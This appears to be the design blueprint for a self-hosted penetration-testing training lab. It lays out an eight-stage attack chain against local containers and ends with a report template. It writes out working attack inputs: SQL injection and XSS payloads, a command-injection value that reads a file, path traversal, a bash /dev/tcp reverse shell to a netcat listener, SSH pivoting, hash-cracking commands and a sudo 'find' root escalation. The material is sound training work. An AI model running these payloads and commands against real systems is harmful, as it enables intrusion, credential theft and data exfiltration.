# BlackBox — Design Blueprint

The lab is a chain: each stage feeds the next, the way a real engagement does. Work it in order.
Difficulty tags: 🟢 surface · 🟡 tool-assisted · 🔴 requires access you had to earn.

---

## Stage 0 — OSINT  🟢
**Surface:** `/team` (employee list + username scheme), HTML comments (view-source), `robots.txt`.
**Do:** `curl -s localhost:8080/team | grep -i flag` · view-source the homepage · `curl localhost:8080/robots.txt`.
**Tools:** `osint-curl`, `osint-whatweb`, `osint-exiftool` *(new: drop a doc in `/upload`, pull author metadata)*.
**Yields:** FLAG-01, and the `robots.txt` note that seeds Stage 2.
**Learn:** usernames (`jdoe`, `alice`…) become your Hydra/John wordlist later.

## Stage 1 — Reconnaissance  🟢
**Surface:** four hosts on `172.30.0.0/24`, several open ports, spoofed old banners.
**Do:** `nmap -sV -p- localhost` (via the mapped ports) — note MySQL 5.7 on 3306, the `Apache/2.4.49`
banner on 8081, and the `Server: Apache/2.4.49 … PHP/5.6.40` header the web app *claims*.
**Tools:** `recon-nmap`, your `recon-ipsweeper` + `recon-portscanner` (run them from a web foothold
later to sweep the internal subnet), `recon-nslookup`.
**Yields:** FLAG-02 (legacy banner). Feeds Aegis's CVE-matching module.

## Stage 2 — Enumeration  🟡
**Surface:** `/admin`, `/backup/app.py.bak`, `/tools`, `/uploads`, plus product/search endpoints.
**Do:** `gobuster dir -u http://localhost:8080 -w <wordlist>` → find `/backup` → grab `app.py.bak`
(DB creds + a flag). `nikto` *(new)* the web + legacy hosts.
**Tools:** `enum-gobuster`, `enum-whatweb`, `enum-nikto` *(new)*.
**Yields:** FLAG-03 + leaked `webapp:webapp_p4ss` DB creds.

## Stage 3 — Initial access (web / OWASP Top 10)  🟡→🔴
The rich stage. Planted, all real:

| Vuln | Where | Try | Flag |
|------|-------|-----|------|
| SQLi (auth bypass) | `/login` | `admin' -- ` | (foothold) |
| SQLi (UNION dump) | `/login`, `/search` | `sqlmap -u '…/search?q=x' --dump` | FLAG-04 |
| Reflected XSS | `/search?q=` | `<script>alert(1)</script>` | FLAG-05 |
| Stored XSS | `/feedback` | persisted payload renders raw | FLAG-06 |
| IDOR | `/profile?id=` | walk `id=1` (admin) | FLAG-07 |
| SSRF | `/fetch?url=` | `http://172.30.0.20/` (internal-only) | FLAG-08 |
| Command injection | `/tools` (admin) | `127.0.0.1; cat /flag.txt` | FLAG-09 |
| LFI | `/page?file=` | `../../../content/secret.txt` | FLAG-10 |
| Upload → RCE | `/upload` + `/run?cmd=` | drop a script, execute | FLAG-11 |

**Tools:** `web-burpsuite`, `web-owaspzap`, `web-sqlmap` *(new)*, `scan-aegis` (see which of these it
flags), `traffic-wireshark` (the login POST + MySQL are plaintext on the bridge — sniff the creds).
**The intended web toehold:** command injection at `/tools` or the `/run?cmd=` endpoint gives you
code exec on the `web` container. **This is your pivot point.**

## Stage 4 — Credential discovery  🟡
**Do:** from the UNION dump / IDOR you now hold MD5 hashes. Crack them:
`john --format=raw-md5 --wordlist=rockyou.txt hashes.txt` (or `hashcat -m 0`).
**Tools:** `cred-john`, `cred-hashcat` *(new)*, `cred-hydra` (alternatively brute `/login` directly).
**Yields:** FLAG-12 (cracking milestone) and — critically — `jdoe:Winter2024!`, reused on the
internal box. `secret_note` on jdoe tells you where it's reused.

## Stage 5 — Lateral movement  🔴 *(new skills live here)*
You have RCE on `web` and a valid internal credential. `web` has no host port to the internal box —
you must pivot.
**Do:** from your `web` shell, sweep `172.30.0.0/24` (your ipsweeper/portscanner earn their keep),
find `172.30.0.30:22`, SSH in as `jdoe`. Then read `~/user.txt`.
**New tools/techniques to learn (you asked for exactly this):**
- **Reverse shells beyond Metasploit** — turn `/run?cmd=` into a `bash -i >& /dev/tcp/…` or
  `python3 -c '…pty…'` reverse shell to a `nc -lvnp 4444` listener; then **upgrade the dumb shell to
  a full TTY** (`python3 -c 'import pty;pty.spawn("/bin/bash")'`, `stty raw -echo`). This is the #1
  thing to add after "I only know SSH/Metasploit."
- **Pivoting** — `pivot-proxychains` + SSH dynamic forward (`ssh -D 1080 jdoe@172.30.0.30`),
  or `pivot-chisel` / `pivot-ligolo` *(new)* to tunnel your Kali tools through the web foothold into
  the internal subnet.
**Yields:** FLAG-13.

## Stage 6 — Privilege escalation  🔴
**Do:** as `jdoe`, run `sudo -l` → you can run `find` as root → GTFOBins:
`sudo find . -exec /bin/sh \; -quit` → root.
**New tools:** `privesc-linpeas` (auto-enumerate the box), `privesc-pspy` (watch for cron/processes),
`privesc-gtfobins` (the technique).
**Yields:** FLAG-14 (`/root/root.txt`).

## Stage 7 — Sensitive-data access  🔴
**Do:** as root, read `/root/crown_jewels/` — fake customer PII + the final flag. Exfiltrate it the
way you'd document a real breach.
**Yields:** FLAG-15 — game over.

## Stage 8 — Report
Write it up in `reports/REPORT_TEMPLATE.md`: exec summary, per-finding CVSS + evidence + remediation,
the full attack narrative (0→7), and the **Aegis-vs-ZAP appendix**. This is the portfolio artifact.

---

## What's built vs. what to build next

**Built and runnable now:** the full 0→8 chain in starter form — every stage above works.

**Good extensions (each is its own learning exercise):**
- Expose a real `.git` directory (`git init` in a served dir) for `git-dumper` practice.
- Add a JWT with `alg:none` / weak-secret flaw on an `/api` endpoint.
- Add an XXE endpoint (XML parser) and a deserialization flaw.
- Second internal host reachable only via SSRF (deepens the pivot).
- Swap MySQL for PostgreSQL to match your DBA background and vary the sqlmap syntax.
- Seed an image with GPS/author EXIF for a real `exiftool` OSINT step.
- A cron job on `internal` running a `jdoe`-writable script → alternative privesc for `pspy`.
